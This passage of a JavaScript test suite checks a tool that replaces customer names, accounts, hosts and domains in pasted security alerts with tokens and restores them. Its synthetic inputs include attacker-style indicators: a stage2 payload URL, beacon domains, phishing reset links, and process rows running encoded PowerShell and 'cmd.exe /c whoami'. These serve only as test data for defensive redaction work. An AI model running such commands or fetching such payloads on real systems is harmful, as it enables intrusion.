    gone: ['fs01', 'wpad', 'nas', 'svc', 'backup', 'printer', 'dc.contoso'], mustNot: [/@backup/] },
  { name: 'EXT customer: UPNSuffix and DnsDomain values, their subdomains and their other spellings', opts: EXT_OFF,
    input: 'UPNSuffix: fabrikam-hr.com\nDnsDomain: tailspin-ops.net\nmx2.fabrikam-hr.com relays for hr@fabrikam-hr.example\nfabrikam-hr.net\nsrv.tailspin-ops.net',
    gone: ['fabrikam-hr', 'tailspin-ops', 'mx2', 'srv.'], mustNot: [/@fabrikam/] },
  { name: 'EXT customer: the domain of domain\\user and its spellings', opts: EXT_OFF,
    input: 'FABRIKAM\\jdoe on www.fabrikam.com\nmail for jdoe@fabrikam.example', gone: ['fabrikam', 'jdoe'], mustNot: [/@fabrikam/i] },
  { name: 'EXT customer: a host\'s domain (HostName, a known host, a Windows default name)', opts: EXT_OFF,
    input: 'Hostname: ws-fin-07.northwind-ops.com\nComputer Name: ws-fin-08\nSeen ws-fin-08.northwind-ops.com and northwind-ops.com\nDESKTOP-4F1KQ9A.tailspin-it.com then tailspin-it.com',
    gone: ['ws-fin-07', 'ws-fin-08', 'northwind-ops', 'DESKTOP-4F1KQ9A', 'tailspin-it'] },
  { name: 'EXT customer: Watch List terms always win', opts: EXT_OFF, terms: 'Adatum = ORG\nwoodgrove-pay.com = DOMAIN',
    input: 'Beacon to adatum-cdn.net and woodgrove-pay.com\nmail from ops@adatum-mail.example', gone: ['adatum', 'woodgrove'], mustNot: [/@adatum/i] },
  { name: 'EXT customer: hosts under a tenant suffix keep their rules', opts: EXT_OFF,
    input: 'https://abcd0123.blob.core.windows.net/backup-sql-01/db.bak\nTenant: contoso-demo.onmicrosoft.com\nhttps://contoso.service-now.com/sc_task.do?sys_id=0123456789abcdef0123456789abcdef',
    gone: ['abcd0123', 'backup-sql-01', 'contoso-demo', 'contoso.service-now'] },
  { name: 'EXT customer: a labelled account (UPN, User Name) is the customer\'s, a sender is not', opts: EXT_OFF,
    input: 'UserPrincipalName: x.y@fabrikam-partner.example\nUser Name: jdoe@fabrikam-it.example\nSender: billing@phish-verify.example\nCc: ops@fabrikam-it.example',
    must: [/^UserPrincipalName: USER_\d+\nUser Name: USER_\d+\nSender: USER_\d+@phish-verify\.example\nCc: USER_\d+$/] },
  { name: 'EXT customer: the case\'s saved ORG and domain\\user accounts count', opts: EXT_OFF, poison: [['northwind', 'ORG'], ['litware\\okatz', 'USER']],
    input: 'Relay northwind-traders.net\nVPN litware.com\nfrom ops@northwind-traders.example', gone: ['northwind', 'litware'], mustNot: [/@northwind/] },
  // Links on external hosts.
  { name: 'EXT link off: host and path stay, secrets in the query, emails, GUIDs and known values are still replaced', opts: EXT_OFF,
    input: 'User Name: jdoe99\nhttps://login-verify-portal.net/u/jdoe99/reset?token=Xq9vL2mN8pR4tW6yZ1bC3dF5gH7jK0aS2eU4iO6uY8&email=dana.levi@contoso-hq.example&tid=11111111-2222-4333-8444-555555555555',
    gone: ['jdoe99', 'Xq9vL2mN8pR4tW6yZ1bC3dF5gH7jK0aS2eU4iO6uY8', 'dana.levi', '11111111-2222'], keep: ['https://login-verify-portal.net/u/', '/reset?token=', '&email=USER_', '&tid=GUID_'] },
  { name: 'EXT link off: host-shaped labels, random path segments and links without a scheme stay byte for byte', opts: EXT_OFF, exact: true,
    input: 'Payload: http://srv-files-01.badhost.net/drop/stage2.bin\nBeacon: https://cdn7-node.update-cdn-check.com/a/b\nRemoteUrl: update-cdn-check.com/payload/stage2.bin\n' +
      'Clicked: https://login-verify-portal.xyz/s/aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY/download\n<a href="https://login-verify-portal.net/secure/session">link</a>' },
  { name: 'EXT bare names off: host-shaped first labels of an external domain stay', opts: EXT_OFF, exact: true,
    input: 'Beacon to cdn7-node.update-cdn-check.com every 60s\nResolved WEB-PRD-07.evilcorp.net\nDomain: update-cdn-check.com\nSender domain: phish-verify.example' },
  { name: 'EXT link on (the default): the same link keeps 1.14.0\'s rules', input: 'Payload: http://srv-files-01.badhost.net/drop/stage2.bin',
    must: [/^Payload: http:\/\/DOMAIN_01\/drop\/stage2\.bin$/] },
  // Fixture 2 and the IOCs stay byte for byte with the checkbox off too.
  { name: 'EXT Fixture 2 block off: unchanged', opts: EXT_OFF, exact: true, input: FIXTURE_2.join('\n') },
  { name: 'EXT IOCs off: a defanged link and a public IP stay whole', opts: EXT_OFF, exact: true, input: IOC_URL + '\nsrc ' + PUBLIC_IP },
  { name: 'EXT a Google Forms link off: unchanged', opts: EXT_OFF, exact: true, input: 'Clicked URL: ' + FORMS },
  { name: 'EXT the MDI paste off: every customer value still tokenized, Restore round trip', opts: EXT_OFF, input: MDI_PASTE, roundTrip: true,
    gone: ['jdoe', 'mlevi2', 'ws-fin-07', 'contoso', domPart(SD_A), AAD_GUID, DEV_SHA, DEV_SHA2, '203.0.113.45', '10.20.30.40'], // allow-real-looking
    mustNot: [/CARD_/, /NAME_/] },
  // From the independent review before shipping (each failed on the first build).
  { name: 'EXT review: a dotted name a detector calls a host stays a HOST token, and its domain the customer\'s', opts: EXT_OFF,
    input: '<Event><System><Computer>DC01.northwind-ops.com</Computer></System></Event>\n<Data Name="WorkstationName">WS-FIN-09.northwind-ops.com</Data>\n' +
      'CEF:0|Vendor|Product|1.0|100|Alert|5|shost=ws-fin-10.northwind-ops.com dhost=update-cdn-check.com suser=jdoe\nNov  1 10:00:00 fw01.northwind-ops.com sshd[123]: Accepted password for jdoe\n' +
      'copy \\\\fs01.northwind-ops.com\\share\\a.txt\nTimestamp,DeviceName,RemoteUrl\n2026-11-01,ws-fin-11.northwind-ops.com,update-cdn-check.com\nRelay northwind-ops.com',
    gone: ['DC01', 'WS-FIN-09', 'ws-fin-10', 'fw01', 'fs01', 'ws-fin-11', 'northwind-ops'],
    // A host field holding a bare domain (dhost=) is a host token, as in 1.14.0, and the same value elsewhere gets the same token.
    must: [/ dhost=(HOST_\d+) suser=USER_\d+\n[\s\S]*,\1\nRelay DOMAIN_\d+$/] },
  { name: 'EXT review: a machine named by a device, computer, endpoint or source-host label, "on host" or "<name>$" keeps its domain tokenized', opts: EXT_OFF,
    input: 'Computer: ws-fin-21.northwind-ops.com\nDevice: ws-fin-22.northwind-ops.com\nEndpoint: ws-fin-23.northwind-ops.com\nsrc_host: ws-fin-24.northwind-ops.com\n' +
      'DeviceName  ws-fin-25.northwind-ops.com\nAlert raised on host ws-fin-26.northwind-ops.com by user jdoe\nws-fin-27.northwind-ops.com$ logged on\nDNS to update-cdn-check.com',
    gone: ['ws-fin-2', 'northwind-ops'], keep: ['DNS to update-cdn-check.com'] },
  { name: 'EXT review: a customer domain from an earlier paste (UPNSuffix, DnsDomain, Account Domain, a host\'s domain, a UPN) stays tokenized', opts: EXT_OFF,
    pre: ['UPNSuffix: fabrikam-hr.com', 'DnsDomain: tailspin-ops.net', 'Account Domain: northwind-ops.com', 'seen DESKTOP-4F1KQ9A.tailspin-it.com', 'UserPrincipalName: dana@woodgrove-hr.example'],
    input: 'Relay mx2.fabrikam-hr.com and fabrikam-hr.com\nSeen srv.tailspin-ops.net, northwind-ops.com and vpn.tailspin-it.com\nmail dana@woodgrove-hr.example and it@woodgrove-hr.example',
    gone: ['fabrikam-hr', 'tailspin-ops', 'northwind-ops', 'tailspin-it', 'woodgrove'] },
  { name: 'EXT review: the same, when the earlier pastes ran with the checkbox on', opts: EXT_OFF, preOpts: { optExtDomain: true },
    pre: ['UPNSuffix: fabrikam-hr.com', 'DnsDomain: tailspin-ops.net', 'Account Domain: northwind-ops.com', 'seen DESKTOP-4F1KQ9A.tailspin-it.com', 'UserPrincipalName: dana@woodgrove-hr.example'],
    input: 'Relay mx2.fabrikam-hr.com and fabrikam-hr.com\nSeen srv.tailspin-ops.net, northwind-ops.com and vpn.tailspin-it.com\nmail dana@woodgrove-hr.example and it@woodgrove-hr.example',
    gone: ['fabrikam-hr', 'tailspin-ops', 'northwind-ops', 'tailspin-it', 'woodgrove'] },
  { name: 'EXT review: a domain saved with the checkbox on and no customer signal still comes back readable', opts: EXT_OFF, preOpts: { optExtDomain: true },
    pre: ['DNS query to update-cdn-check.com'], input: 'Beacon to update-cdn-check.com', exact: true },
  { name: 'EXT review: an external address is never merged, whatever its first label (mail., www., corp.)', opts: EXT_OFF,
    pre: ['Customer: Contoso\nlogon CONTOSO\\dana.levi\nRelay mail.contoso-corp.com\nAccount Domain: CORP\nlogon CORP\\jdoe1\nFABRIKAM\\okatz on www.fabrikam.com'],
    input: 'sender dana.levi@mail.phish-verify.example\nsender jdoe1@corp.phish-verify.example\nsender okatz@www.phish-verify.example\nfrom jane.roe@mail.phish-verify.example and janeroe@mail.phish-verify.example',
    gone: ['dana.levi', 'jdoe1', 'okatz', 'jane.roe', 'janeroe'],
    restoreProbe: 'USER_04@mail.phish-verify.example / USER_05@corp.phish-verify.example / USER_06@www.phish-verify.example / USER_07@mail.phish-verify.example / USER_08@mail.phish-verify.example',
    restoreExpect: 'dana.levi@mail.phish-verify.example / jdoe1@corp.phish-verify.example / okatz@www.phish-verify.example / jane.roe@mail.phish-verify.example / janeroe@mail.phish-verify.example',
    check: (out, rows) => { const t = k => tokOfRow(rows, k);
      const ext = ['dana.levi@mail.phish-verify.example', 'jdoe1@corp.phish-verify.example', 'okatz@www.phish-verify.example', 'jane.roe@mail.phish-verify.example', 'janeroe@mail.phish-verify.example'].map(t);
      const internal = [t('contoso\\dana.levi'), t('corp\\jdoe1'), t('fabrikam\\okatz')];
      return [new Set(ext).size !== 5 && 'two external addresses share a token: ' + ext.join(','), ext.some(x => internal.includes(x)) && 'merged into an internal account: ' + ext.join(',') + ' / ' + internal.join(',')].filter(Boolean).join('; '); } },
  { name: 'EXT review: a host the host pass finds later is still a host inside a dotted name, in either order', opts: EXT_OFF, roundTrip: true,
    input: 'srv-app-01 beaconed to srv-app-01.update-cdn-check.com\nresolved srv-app-02.badhost.net then srv-app-02 beaconed', gone: ['srv-app-01', 'srv-app-02'] },
  { name: 'EXT review: a known value as a label of an external name or link host is not shown', opts: EXT_OFF, pre: ['User Name: okatz77'],
    input: 'User Name: jdoe99\nbeacon jdoe99.update-cdn-check.com and https://jdoe99.update-cdn-check.com/a\nphish okatz77.login-verify-portal.net and https://jdoe99-files.net/a',
    gone: ['jdoe99', 'okatz77'] },
  { name: 'EXT review 2: the customer\'s NetBIOS name or domain label glued into an external name is not shown', opts: EXT_OFF,
    input: 'logon CONTOSO\\dana.levi\nbeacon contoso-vpn.com; it@contoso-hq.example\nAccount Domain: NORTHWIND\nClicked https://northwind-sso.login-verify-portal.net/a\nUPNSuffix: tailspin-corp.local\nbeacon tailspin-corp-vpn.com and tailspincorp.net',
    gone: ['contoso', 'northwind', 'tailspin-corp', 'tailspincorp'] },
  { name: 'EXT review 2: a role-code host the host pass finds is still a host inside an external name', opts: EXT_OFF, roundTrip: true,
    input: 'abcd-ny-sql beaconed; DNS abcd-ny-sql.update-cdn-check.com; https://abcd-ny-sql.update-cdn-check.com/a', gone: ['abcd-ny-sql'] },
  { name: 'EXT review 2: a dotted user name or a surname written in a domain is not shown', opts: EXT_OFF,
    input: 'User Name: dana.levi\nbeacon dana.levi.update-cdn-check.com and dana-levi.update-cdn-check.com\nDisplay Name: Noa Shamir\nVisited shamir-payroll.com',
    gone: ['dana', 'levi', 'shamir'] },
  { name: 'EXT review 2: a host field holding a bare domain does not make its first label the customer\'s', opts: EXT_OFF,
    input: 'dhost=update-cdn-check.net\nDNS update-cdn-check.com', must: [/^dhost=HOST_01\nDNS update-cdn-check\.com$/] },
  { name: 'EXT review: organizations found in a CSV column or by a legal suffix count from the first line', opts: EXT_OFF,
    input: 'Url,Customer Name,Alert\nhttps://northwind-vpn.com/login,Northwind,Phish\nClicked https://verify-portal-inc.net/x and verifyportal.net\nVendor: Verify Portal Inc',
    gone: ['northwind', 'verify-portal', 'verifyportal'] },
  { name: 'EXT review: a person\'s name written in a domain is not shown', opts: EXT_OFF,
    input: 'Display Name: Dana Levi\nClicked https://dana-levi-invoice.com/pay and danalevi-pay.com', gone: ['dana', 'levi'] },
  { name: 'EXT review: a Watch List term of two words, whatever its prefix', opts: EXT_OFF, terms: 'Blue Harbor\nRed Cedar = PROJECT',
    input: 'Beacon to blueharbor-cdn.net and blue-harbor.com, mail ops@blueharbor.example\nredcedar-files.net', gone: ['blueharbor', 'blue-harbor', 'redcedar'] },
];

// Release R7 (1.14.4, 7 Nov 2026): names, organizations and hosts, round 2 (docs/ROADMAP.md R7). All values are synthetic.
// Same fields as the Runner group, plus `reviewHas` / `reviewNot`: originals that must (or must not) be offered in the
// review queue as low-confidence detections. Every case failed on 1.14.3.
const R7_SUB = 'Customer: Fabrikam\nSubgroup Delivery\nFabrikam_NorthwindGermany\nTicket subgroup: Fabrikam_NorthwindGermany\n' +
  'Fabrikam_northwindgermany | Suspicious sign-in from an unfamiliar location\nTags: fabrikam_northwindgermany mdr_t1\n' +
  'Requester\nFabrikam - Karim Haddad (Northwind-Riverside)\nTo: Fabrikam - Northwind Germany - Lukas Brönner\nIT-Administrator NORTHWIND Germany';
const R7_EXPLORER = 'C:\\Windows\\explorer.exe';
const R7_TSV_HEAD = 'Timestamp\tProcess\tParent command line\tHost\tIP\n' +
  '2026-11-07T10:01:00Z\tpowershell.exe\t' + R7_EXPLORER + '\tmkt-laptop\t192.0.2.41\n' +
  '2026-11-07T10:02:00Z\tcmd.exe\t' + R7_EXPLORER + '\tsales-laptop\t192.0.2.42';
const R7_TSV_ROWS = '2026-11-07T10:01:00Z\tpowershell.exe -enc AAAA\t' + R7_EXPLORER + '\tmkt-laptop\t192.0.2.41\n' +
  '2026-11-07T10:02:00Z\tcmd.exe /c whoami\t' + R7_EXPLORER + '\thr-desk\t192.0.2.42\n' +
  '2026-11-07T10:03:00Z\tcmd.exe /c hostname\t' + R7_EXPLORER + '\tread-only\t192.0.2.43';
const R7_KV_ROWS = 'ts=2026-11-07T10:01:00Z process=powershell.exe parent_cmdline="' + R7_EXPLORER + '" mkt-laptop 192.0.2.41\n' +
  'ts=2026-11-07T10:02:00Z process=cmd.exe parent_cmdline="' + R7_EXPLORER + '" hr-desk 192.0.2.42\n' +
  'ts=2026-11-07T10:03:00Z process=cmd.exe parent_cmdline="' + R7_EXPLORER + '" in-progress 192.0.2.43';
const R7_PROSE_WORDS = 'web-browsing, follow-up, step-by-step, read-only, built-in, sign-in, third-party, real-time';
const R7 = [
  // R7.1 A subsidiary or subgroup name
  { name: 'R7.1 subgroup: no piece of it stays, its brand is ORG everywhere, the country stays', input: R7_SUB,
    gone: ['Fabrikam', 'Northwind', 'Karim', 'Haddad', 'Riverside', 'Lukas', 'Brönner'],
    keep: ['Subgroup Delivery\n', 'Ticket subgroup: ', ' | Suspicious sign-in from an unfamiliar location', ' mdr_t1', '\nIT-Administrator '],
    must: [/^Customer: (ORG_\d+)\nSubgroup Delivery\n\1_(ORG_\d+)Germany\nTicket subgroup: \1_\2Germany\n\1_\2germany \| Suspicious sign-in from an unfamiliar location\nTags: \1_\2germany mdr_t1\nRequester\n\1 - NAME_\d+ \(\2-GEO_\d+\)\nTo: \1 - \2 Germany - NAME_\d+\nIT-Administrator \2 Germany$/] },
  { name: 'R7.1 subgroup without a Customer line, with Restore', roundTrip: true,
    input: 'Subgroup Delivery\nFabrikam_NorthwindGermany\nTicket subgroup: Fabrikam_NorthwindGermany\nNorthwind Germany asked for a call.',
    gone: ['Fabrikam', 'Northwind'], must: [/^Subgroup Delivery\n(ORG_\d+)_(ORG_\d+)Germany\nTicket subgroup: \1_\2Germany\n\2 Germany asked for a call\.$/] },
  { name: 'R7.1 the subgroup in the next paste of the case', pre: [R7_SUB],
    input: 'Northwind asked about fabrikam_northwindgermany again.', gone: ['Northwind', 'fabrikam'],
    must: [/^ORG_02 asked about ORG_01_ORG_02germany again\.$/] },
  { name: 'R7.1 a subgroup field that names a support tier stays',
    input: 'Ticket subgroup: Tier 2\nSubgroup: SOC T2\nSubgroup Delivery\nFabrikam_Northwind',
    must: [/^Ticket subgroup: Tier 2\nSubgroup: SOC T2\nSubgroup Delivery\n(ORG_\d+)_(ORG_\d+)$/] },
  // R7.2 With a known org: a brand and a site in the parenthesis, and the three-part label
  { name: 'R7.2 known org: NAME, then ORG and GEO in the parenthesis', input: 'Customer: Fabrikam\nRequester\nFabrikam - Karim Haddad (Northwind-Riverside)\nAssignee*',
    gone: ['Karim', 'Haddad', 'Northwind', 'Riverside'], must: [/^Customer: (ORG_\d+)\nRequester\n\1 - NAME_\d+ \((?!\1-)(ORG_\d+)-GEO_\d+\)\nAssignee\*$/] },
  { name: 'R7.2 known org: three parts, ORG - ORG Germany - NAME, in a To line', input: 'Customer: Fabrikam\nTo: Fabrikam - Northwind Germany - Lukas Brönner',
    gone: ['Lukas', 'Brönner', 'Northwind'], must: [/^Customer: (ORG_\d+)\nTo: \1 - (?!\1 )(ORG_\d+) Germany - NAME_\d+$/] },
  { name: 'R7.2 three parts on their own line; lines with no person shape stay',
    input: 'Customer: Fabrikam\nFabrikam - Northwind Germany - Lukas Brönner\nFabrikam - Release Notes - Version Two\nFabrikam - Weekly Report - Shift Handover\nFabrikam - DFIR - Lateral Movement\nthe next shift starts at 08:00.',
    gone: ['Lukas', 'Brönner', 'Northwind'], keep: [' - Release Notes - Version Two\n', ' - Weekly Report - Shift Handover\n', ' - DFIR - Lateral Movement\nthe next shift starts at 08:00.'],
    must: [/^Customer: (ORG_\d+)\n\1 - (ORG_\d+) Germany - NAME_\d+\n/] },
  // R7.3 A message author line glued to a Runner button
  { name: 'R7.3 author line glued to "Copy as close note"', roundTrip: true,
    input: 'Customer: Fabrikam\nFabrikam - Petra LindqvistCopy as close note\nPlease isolate the host.\nCopy\nPetra Lindqvist',
    gone: ['Petra', 'Lindqvist'], must: [/^Customer: (ORG_\d+)\n\1 - (NAME_\d+)Copy as close note\nPlease isolate the host\.\nCopy\n\2$/] },
  { name: 'R7.3 author line glued to "Copy"', input: 'Customer: Fabrikam\nFabrikam - Petra LindqvistCopy\nCopy as close note',
    gone: ['Petra', 'Lindqvist'], must: [/^Customer: (ORG_\d+)\n\1 - NAME_\d+Copy\nCopy as close note$/] },
  // R7.4 Signature blocks after a closing
  { name: 'R7.4 Thanks and regards: first-name line, full name, title and company',
    input: 'Hello Lukas,\nthe host was isolated.\nThanks and regards,\nLukas\nLukas Brenner\nIT-Administrator NORTHWIND Germany',
    gone: ['Lukas', 'Brenner', 'NORTHWIND'], must: [/^Hello (NAME_\d+),\nthe host was isolated\.\nThanks and regards,\n\1\n\1\nIT-Administrator ORG_\d+ Germany$/] },
  { name: 'R7.4 Mit freundlichen Grüßen: title, a pipe and a company with a legal suffix',
    input: 'Customer: Fabrikam\nMit freundlichen Grüßen\nLukas Brönner\nIT-Administrator | Northwind Germany GmbH',
    gone: ['Lukas', 'Brönner', 'Northwind'], must: [/^Customer: (ORG_\d+)\nMit freundlichen Grüßen\nNAME_\d+\nIT-Administrator \| (?!\1 )ORG_\d+ Germany GmbH$/] },
  { name: 'R7.4 Cordialement: first name, full name, French title and company',
    input: 'Cordialement,\nPetra\nPetra Lindqvist\nResponsable Sécurité - Northwind France',
    gone: ['Petra', 'Lindqvist', 'Northwind'], must: [/^Cordialement,\n(NAME_\d+)\n\1\nResponsable Sécurité - ORG_\d+ France$/] },
  { name: 'R7.4 Kind regards with "title, company", and בברכה with a first-name line',
    input: 'Kind regards,\nKarim Haddad\nSecurity Engineer, Fabrikam\n\nבברכה,\nKarim\nKarim Haddad',
    gone: ['Karim', 'Haddad', 'Fabrikam'], must: [/^Kind regards,\n(NAME_\d+)\nSecurity Engineer, ORG_\d+\n\nבברכה,\n\1\n\1$/] },
  { name: 'R7.4 a first-name line above the full name: the surname never shows',
    input: 'Regards,\nKarim\nKarim Haddad\nIT-Admin | NWDE-IT', gone: ['Karim', 'Haddad', 'NWDE'],
    must: [/^Regards,\n(NAME_\d+)\n\1\nIT-Admin \| ORG_\d+$/] },
  { name: 'R7.4 a signature that is a team: the company is ORG, single words stay',
    input: 'Regards,\nSOC Team\nShift Lead | Fabrikam\n\nthe next shift starts at 08:00; strike two.',
    gone: ['Fabrikam'], keep: ['Regards,\nSOC Team\nShift Lead | ', '\n\nthe next shift starts at 08:00; strike two.'], mustNot: [/NAME_\d+/] },
  // R7.5 Greetings
  { name: 'R7.5 greetings take the person\'s token; "Hello team," and an unknown first name stay',
    // R11 (1.14.9): "Marta" is a first name of the larger lists now, so the unknown first name is an invented one.
    input: 'Customer: Fabrikam\nTo: Fabrikam - Lukas Brönner\n\nHello Lukas,\nplease check.\nHi Lukas, Dear Lukas,\nHello team,\nHello Zebulor,\nThe team will check.',
    gone: ['Lukas', 'Brönner'], keep: ['\nHello team,\nHello Zebulor,\nThe team will check.'],
    must: [/^Customer: ORG_\d+\nTo: ORG_\d+ - (NAME_\d+)\n\nHello \1,\nplease check\.\nHi \1, Dear \1,\nHello team,/] },
  // R7.6 A name after a role
  { name: 'R7.6 a name after a role: "Domain Admin - First Last"; the account cell is USER, linked to the person',
    input: 'jbrenner | Domain Admin - Lukas Brenner\nsvc-backup | Backup Operator - Backup Service\nExchange Admin - Mailbox Audit',
    gone: ['Lukas', 'Brenner', 'jbrenner'], keep: ['\nsvc-backup | Backup Operator - Backup Service\nExchange Admin - Mailbox Audit'],
    must: [/^USER_\d+ \| Domain Admin - NAME_\d+\n/],
    check: (out, rows) => { const n = tokOf(rows, 'lukas brenner'); return relOf(rows, 'jbrenner') === n ? '' : 'jbrenner is not linked to ' + n; } },
  // R7.7 A shared mailbox as the requester
  { name: 'R7.7 shared-mailbox requester: one USER token in the field, a To line and the header bar', roundTrip: true,
    input: 'Requester\nitops-NWDE\nAssignee*\nTo: itops-NWDE, Contoso - Shift Leads\nFABitops-NWDEOpen Incident #123456',
    gone: ['itops', 'NWDE'], keep: ['Open Incident #123456', ', Contoso - Shift Leads'],
    must: [/^Requester\n(USER_\d+)\nAssignee\*\nTo: \1, Contoso - Shift Leads\n(ORG_\d+)\1Open Incident #123456$/] },
  { name: 'R7.7 the header bar without an org in front, another status', input: 'Requester\nitops-NWDE\nitops-NWDEPending Incident #123457',
    gone: ['itops', 'NWDE'], must: [/^Requester\n(USER_\d+)\n\1Pending Incident #123457$/] },
  // R7.8 A lost line break after "account"
  { name: 'R7.8 "account.reset" with a lost line break is not a user; a real account still is',
    input: 'Please reset the credentials of the affected user account.reset their credentials and revoke sessions.\nThe user account jane.roe99 was disabled.',
    gone: ['jane.roe99'], keep: ['affected user account.reset their credentials'], must: [/account USER_\d+ was disabled\.$/] },
  { name: 'R7.8 a saved map holding "account.reset" changes nothing', poison: [['account.reset', 'USER']], exact: true,
    input: 'Please reset the credentials of the affected user account.reset their credentials.' },
  // R7.9 Internal server FQDNs
  { name: 'R7.9 internal server FQDN: HOST.DOMAIN, the bare name and the stray ")" share the host token',
    input: 'Pixel-8-Pro (host 192.0.2.40) failed to be connected to by abcde1srv042.corp.local\nabcde1srv042 rebooted; ABCDE1SRV042) came back.',
    gone: ['abcde1srv042', 'corp.local'], keep: ['Pixel-8-Pro (host '],
    must: [/by (HOST_\d+)\.DOMAIN_\d+\n\1 rebooted; \1\) came back\.$/] },
  // The NetBIOS name read from "Domain:" keeps its own token here: folded into corp.local, Restore would give the host back
  // as abcde1srv042.CORP (one token, one original). Folding still happens where the engine already folds (domain\user first).
  { name: 'R7.9 the domain token is the domain written elsewhere; a child domain and a DnsDomain stay one token; public suffixes do not change; Restore is exact',
    input: 'Domain: CORP\nUPNSuffix: corp.local\nDnsDomain: emea.corp.local\nServers abcde1srv042.corp.local, dc01.emea.corp.local, fin-sql.corp.local, web01.corp.local\nCORP\\jdoe via srv01.fabrikam.com',
    gone: ['abcde1srv042', 'dc01', 'fin-sql', 'web01', 'corp', 'emea', 'fabrikam'], roundTrip: true,
    must: [/^Domain: (DOMAIN_\d+)\nUPNSuffix: (DOMAIN_\d+)\nDnsDomain: (DOMAIN_\d+)\nServers (HOST_\d+)\.\2, (HOST_\d+)\.\3, (HOST_\d+)\.\2, (HOST_\d+)\.\2\n\1\\USER_\d+ via DOMAIN_\d+$/],
    check: out => { const m = out.match(/Servers (HOST_\d+)\.\S+ (HOST_\d+)\.\S+ (HOST_\d+)\.\S+ (HOST_\d+)\./); return m && new Set(m.slice(1)).size === 4 ? '' : 'four servers, not four host tokens'; } },
  { name: 'R7.9 the next paste keeps the host and the domain', pre: ['Pixel-8-Pro failed to be connected to by abcde1srv042.corp.local'],
    input: 'abcde1srv042 and corp.local', must: [/^HOST_01 and DOMAIN_01$/] },
  // R7.10 The shapes tried (docs/STATUS.md lists the ones that did not reproduce)
  { name: 'R7.10 one host written three ways in analyst text: bare, with a stray ")", as an FQDN',
    input: 'the device (ws-fin-07) was isolated; ws-fin-07) rebooted, then ws-fin-07.fabrikam.local reconnected and WS-FIN-07 was scanned.',
    gone: ['ws-fin-07', 'fabrikam'], must: [/^the device \((HOST_\d+)\) was isolated; \1\) rebooted, then \1\.DOMAIN_\d+ reconnected and \1 was scanned\.$/] },
  { name: 'R7.10 a company word with a hyphen and a digit in a signature is ORG, not HOST',
    input: 'Kind regards,\nPetra Lindqvist\nIT Security | NW-Tech2 AB', gone: ['Petra', 'Lindqvist', 'NW-Tech2'],
    mustNot: [/HOST_\d+/], must: [/^Kind regards,\n(NAME_\d+)\nIT Security \| ORG_\d+ AB$/] },
  { name: 'R7.10 a company line after the name keeps its line break',
    input: 'Best regards,\nLukas Brenner\nNorthwind-IT GmbH', gone: ['Lukas', 'Brenner', 'Northwind'],
    must: [/^Best regards,\nNAME_\d+\nORG_\d+(?: GmbH)?$/] },
  { name: 'R7.10 company names with a hyphen or a digit in signatures',
    input: 'Kind regards,\nPetra Lindqvist\nSecurity Engineer, Fab-Data Solutions\n\nRegards,\nKarim Haddad\nHead of IT - Fabrikam-Nord24',
    gone: ['Fab-Data', 'Fabrikam-Nord24', 'Nord24'], mustNot: [/HOST_\d+/] },
  // R7.11 Host names by position
  { name: 'R7.11 strong: a Host column header; the host is the same token in prose',
    input: R7_TSV_HEAD + '\nThen sales-laptop went offline; follow-up tomorrow.',
    gone: ['mkt-laptop', 'sales-laptop'], keep: ['\tHost\tIP\n', '; follow-up tomorrow.'],
    must: [/\t(HOST_\d+)\t192\.0\.2\.41\n[^\n]*\t(HOST_\d+)\t192\.0\.2\.42\nThen \2 went offline;/], reviewNot: ['mkt-laptop', 'sales-laptop'] },
  { name: 'R7.11 strong: Computer, Device, Endpoint, Machine and Agent columns (CSV)',
    input: 'Time,Computer,Device,Endpoint,Machine,Agent,IP\n10:01,mkt-laptop,hr-desk,ops-box,lab-node,front-desk,192.0.2.41\n10:02,sales-laptop,fin-desk,dev-box,qa-node,back-office,192.0.2.42',
    gone: ['mkt-laptop', 'hr-desk', 'ops-box', 'lab-node', 'front-desk', 'sales-laptop', 'fin-desk', 'dev-box', 'qa-node', 'back-office'], keep: ['Time,Computer,Device,Endpoint,Machine,Agent,IP\n'] },
  { name: 'R7.11 strong: "Host:" next to an "IP:" field; an HTTP Host header stays',
    input: 'Parent command line: ' + R7_EXPLORER + ' | Host: mkt-laptop | IP: 192.0.2.41\nHost: hr-desk\nIP: 192.0.2.42\n\nGET /index.html HTTP/1.1\nHost: intranet-portal\nUser-Agent: curl/8.0',
    gone: ['mkt-laptop', 'hr-desk'], keep: ['\nHost: intranet-portal\nUser-Agent: curl/8.0'],
    must: [/ \| Host: HOST_\d+ \| IP: 192\.0\.2\.41\nHost: HOST_\d+\nIP: 192\.0\.2\.42\n/] },
  { name: 'R7.11 strong: host= next to ip= in a key=value line',
    input: 'ts=2026-11-07T10:01:00Z process=powershell.exe parent_cmdline="' + R7_EXPLORER + '" host=mkt-laptop ip=192.0.2.41',
    gone: ['mkt-laptop'], must: [/ host=HOST_\d+ ip=192\.0\.2\.41$/] },
  { name: 'R7.11 weak: TSV rows, the field between the command line and the IP; everyday words stay; to the review queue',
    input: R7_TSV_ROWS, gone: ['mkt-laptop', 'hr-desk'], keep: ['\tread-only\t192.0.2.43'], reviewHas: ['mkt-laptop', 'hr-desk'] },
  { name: 'R7.11 weak: a bare field before the IP after parent_cmdline="…"; to the review queue',
    input: R7_KV_ROWS, gone: ['mkt-laptop', 'hr-desk'], keep: ['" in-progress 192.0.2.43'], reviewHas: ['mkt-laptop', 'hr-desk'] },
  { name: 'R7.11 weak needs two rows: one row stays, next to a strong host',
    input: 'Host: mkt-laptop | IP: 192.0.2.41\n2026-11-07T10:05:00Z\tcmd.exe\t' + R7_EXPLORER + '\tops-box\t192.0.2.44',
    gone: ['mkt-laptop'], keep: ['\tops-box\t192.0.2.44'] },
  { name: 'R7.11 once found, the same token in prose and in the next paste', pre: ['Parent command line: ' + R7_EXPLORER + ' | Host: mkt-laptop | IP: 192.0.2.41\nHost: hr-desk\nIP: 192.0.2.42'],
    input: 'mkt-laptop was isolated; follow-up on hr-desk and MKT-LAPTOP.', must: [/^(HOST_\d+) was isolated; follow-up on (?!\1)(HOST_\d+) and \1\.$/] },
  { name: 'R7.11 never by shape alone: a saved map holding prose compounds as hosts changes nothing', exact: true,
    poison: R7_PROSE_WORDS.split(', ').map(w => [w, 'HOST']), input: R7_PROSE_WORDS + ', in-progress.' },
  // ---- Found by the independent review before shipping (round 1), each failing on the first build ----
  { name: 'R7 review: account names of two common words in labelled fields stay USER, one token',
    input: 'UPN: it.support@fabrikam.example\nName: it.support\nAccountName: it.support\nUser: CORP\\it.support\nThe it.support account was used.\nAccount Name: service.account\nSource User Name: first.last',
    gone: ['it.support', 'service.account', 'first.last'], must: [/\nUser: DOMAIN_\d+\\(USER_\d+)\nThe \1 account was used\./] },
